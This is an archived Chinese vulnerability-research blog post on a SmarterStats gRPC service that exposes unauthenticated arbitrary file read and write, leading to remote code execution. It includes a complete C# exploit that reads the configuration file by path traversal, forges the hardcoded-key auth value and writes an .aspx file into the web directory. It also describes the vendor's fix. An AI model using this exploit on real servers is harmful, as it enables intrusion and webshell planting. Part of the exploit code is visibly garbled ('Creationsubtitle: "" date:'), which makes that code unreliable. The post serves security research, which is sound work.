---
title: SmarterStats 基于gRPC的RCE | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/smarterstats-grpc-rce
published_at: '2022-06-29'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- .NET
- RCE
- SmarterStats
summary: 分析 SSSvc.exe运行在50003端口上，默认监听0.0.0.0。
license: 版权归原作者所有
content_hash: sha256:d0fc42cc165db0174b6aa33e6292ce9edf445e2a04a2525cc3a5567047a2e20b
---

> **原文标题**：SmarterStats 基于gRPC的RCE | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/smarterstats-grpc-rce>
> **发布日期**：2022-06-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# SmarterStats 基于gRPC的RCE

分析 SSSvc.exe运行在50003端口上，默认监听0.0.0.0。

Y4er2022年6月29日3 分钟阅读

[#.NET](/tags/.NET/)[#RCE](/tags/RCE/)[#SmarterStats](/tags/SmarterStats/)

文章目录

[环境](#环境)[分析](#分析)[exp](#exp)[修复](#修复)[思考](#思考)[参考](#参考)

老外又发洞了

## 环境

2016 8011版本，下载地址：<https://downloads.smartertools.com/smarterstats/100.0.8011/SmarterStats_8011.exe>

安装可以看官方的文档 <https://help.smartertools.com/smarterstats/current/topics/Installation/Installation.aspx>

## 分析

SSSvc.exe运行在50003端口上，默认监听0.0.0.0

![image.png](./images/01.png)

拉到dnspy中看一下

![image.png](./images/02.png)

main函数启动了一个SSCollect服务类。

![image.png](./images/03.png)

服务类调用了`ServiceWorker.StartService()`

![image.png](./images/04.png)

新起了一个线程运行ServiceLifetimeFunction函数

![image.png](./images/05.png)

这里调了`ServiceWorker.Start()`

![image.png](./images/06.png)

start中调用`GrpcManager.StartGrpc()`开启监听gRPC。

继续看gRPC，在StartGrpc中，定义了四个服务

![image.png](./images/07.png)

分别对应

1. Query -> QueryServiceImplementation
2. SiteList -> SiteListServiceImplementation
3. ServiceOperations -> ServiceOperationsServiceImplementation
4. SiteControl -> SiteControlServiceImplementation

并且端口绑定在0.0.0.0:50003上

随便点开一个服务实现来看 QueryServiceImplementation

![image.png](./images/08.webp)

ServiceOperationsServiceImplementation

![image.png](./images/09.webp)

能看到grpc的远程调用函数实现。

先来试一下调用。创建一个csharp的grpc项目，可以直接用[gRPC的example](https://github.com/grpc/grpc/tree/v1.45.0/examples/csharp/RouteGuide/RouteGuideClient)项目

在`Query.BindService(new QueryServiceImplementation()).Intercept(interceptor)`的Query类中，给了我们rpc client的工具类

![image.png](./images/10.webp)

直接把这个dll加入到引用中，然后代码如下。

![image.png](./images/11.png)

这样就调用到了`SStatSvc.Communication.QueryServiceImplementation.GetAvailableQueries(GetAvailableQueriesRequest, ServerCallContext)`

那么接下来就是简单的寻找漏洞点了。

`SStatSvc.Communication.ServiceOperationsServiceImplementation.GetExportedLogsForSite(GetExportedLogsForSiteRequest, IServerStreamWriter<GetExportedLogsForSiteResponse>, ServerCallContext)` 任意文件读取

这里需要关闭dnspy的编译优化才能看到具体逻辑

![image.png](./images/12.webp)

![image.png](./images/13.png)

![image.png](./images/14.webp)

`SStatSvc.Communication.ServiceOperationsServiceImplementation.SaveFileTo(SaveFileToRequest, ServerCallContext)`

任意文件写入

![image.png](./images/15.png)

有个加密key硬编码，等于没用。

![image.png](./images/16.webp)

## exp

```csharp
using Grpc.Core;
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using SmarterStats.Config.Protos;
using Google.Protobuf.WellKnownTypes;
using SmarterStats.Config.Utility;
using System.IO;
using Google.Protobuf;

namespace Routeguide
{
    class Program
    {
        static async Task<int> Main(string[] args)
        {
            var channel = new Channel("172.16.16.132:50003", ChannelCredentials.Insecure);
            ServiceOperations.ServiceOperationsClient client = new ServiceOperations.ServiceOperationsClient(channel);
            GetExportedLogsForSiteRequest request = new GetExportedLogsForSiteRequest();
            request.FileToDownload = @"..\..\MRS\App_Data\Config\AppConfig.xml";
            AsyncServerStreamingCall<GetExportedLogsForSiteResponse> asyncServerStreamingCall = client.GetExportedLogsForSite(request);
            while (await asyncServerStreamingCall.ResponseStream.MoveNext())
            {
                Console.WriteLine(asyncServerStreamingCall.ResponseStream.Current.Data.ToStringUtf8());
            }

            SaveFileToRequest saveFileToRequest = new SaveFileToRequest();
            saveFileToRequest.Filename = @"C:\Program Files (x86)\SmarterTools\SmarterStats\MRS\test.aspx";
            CryptographyHelper cryptographyHelper = new CryptographyHelper(0);
            Timestamp timestamp = Timestamp.FromDateTime(DateTime.UtcNow);
            saveFileToRequest.Creationsubtitle: ""
date: timestamp;
            saveFileToRequest.LastWritesubtitle: ""
date: timestamp;
            cryptographyHelper.SetKey(saveFileToRequest.CreationDate.ToDateTime().ToString("MMddyyyy") + " ksghsfkgjh", null);
            string auth = cryptographyHelper.EncodeToBase64(saveFileToRequest.Filename);
            saveFileToRequest.Auth = auth;
            saveFileToRequest.FileData = ByteString.CopyFromUtf8(File.ReadAllText(@"1.txt"));
            client.SaveFileTo(saveFileToRequest);
            Console.WriteLine("write done.");
            Console.ReadKey();
            return 0;
        }
    }
}
```

## 修复

GetExportedLogsForSite文件读取截取了文件名并且加了鉴权

![image.png](./images/17.png)

SaveFileTo 文件写入限制了后缀白名单并且正则限制了路径

![image.png](./images/18.webp)

## 思考

SmarterStats中为gRPC提供了一个ServiceOperations.ServiceOperationsClient类方便客户端调用，如果没有这个类我们应该怎么构造rpc协议？涉及到rpc，存不存在反序列化问题呢？

wireshark抓包可以看到grpc的请求结构，包括uri、ua、params等，这个东西等我学了之后再说吧。

![image.png](./images/19.webp)

## 参考

1. <https://frycos.github.io/vulns4free/2022/06/17/yet-another-rpc-framework.html>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**CVE-2022-21445 Oracle ADF Faces 反序列化RCE**](/posts/cve-2022-21445-oracle-adf-faces-deserialization-rce/)

[下一篇 →**CVE-2022-26134 Confluence Server Data Center OGNL RCE**](/posts/cve-2022-26134-confluence-server-data-center-ognl-rce/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月24日13 分钟阅读

## [MessagePack-CSharp Typeless Mode Deserialization RCE](/posts/messagepack-csharp-typeless-mode-deserialization-rce/)

MessagePack-CSharp库对于动态类型的处理采用的是Typeless模式，对应的Resolver是TypelessContractlessStandardResolver。

[#RCE](/tags/RCE/)[#.NET](/tags/.NET/)[#MessagePack](/tags/MessagePack/)

[→](/posts/messagepack-csharp-typeless-mode-deserialization-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年3月17日8 分钟阅读

## [CVE-2022-26500 Veeam Backup & Replication RCE](/posts/cve-2022-26500-veeam-backup-replication-rce/)

还有补丁包VeeamBackup&Replication11.0.1.126120220302.zip的下载地址。

[#CVE](/tags/CVE/)[#RCE](/tags/RCE/)[#.NET](/tags/.NET/)

[→](/posts/cve-2022-26500-veeam-backup-replication-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2021年12月4日4 分钟阅读

## [CVE-2021-34992 Orckestra C1 CMS Deserialization RCE](/posts/cve-2021-34992-orckestra-c1-cms-deserialization-rce/)

漏洞描述 Orckestra C1 CMS 6.10存在 .net 反序列化漏洞，需要登录，成因是因为TypeNameHandling.Auto。

[#.NET](/tags/.NET/)[#RCE](/tags/RCE/)

[→](/posts/cve-2021-34992-orckestra-c1-cms-deserialization-rce/)
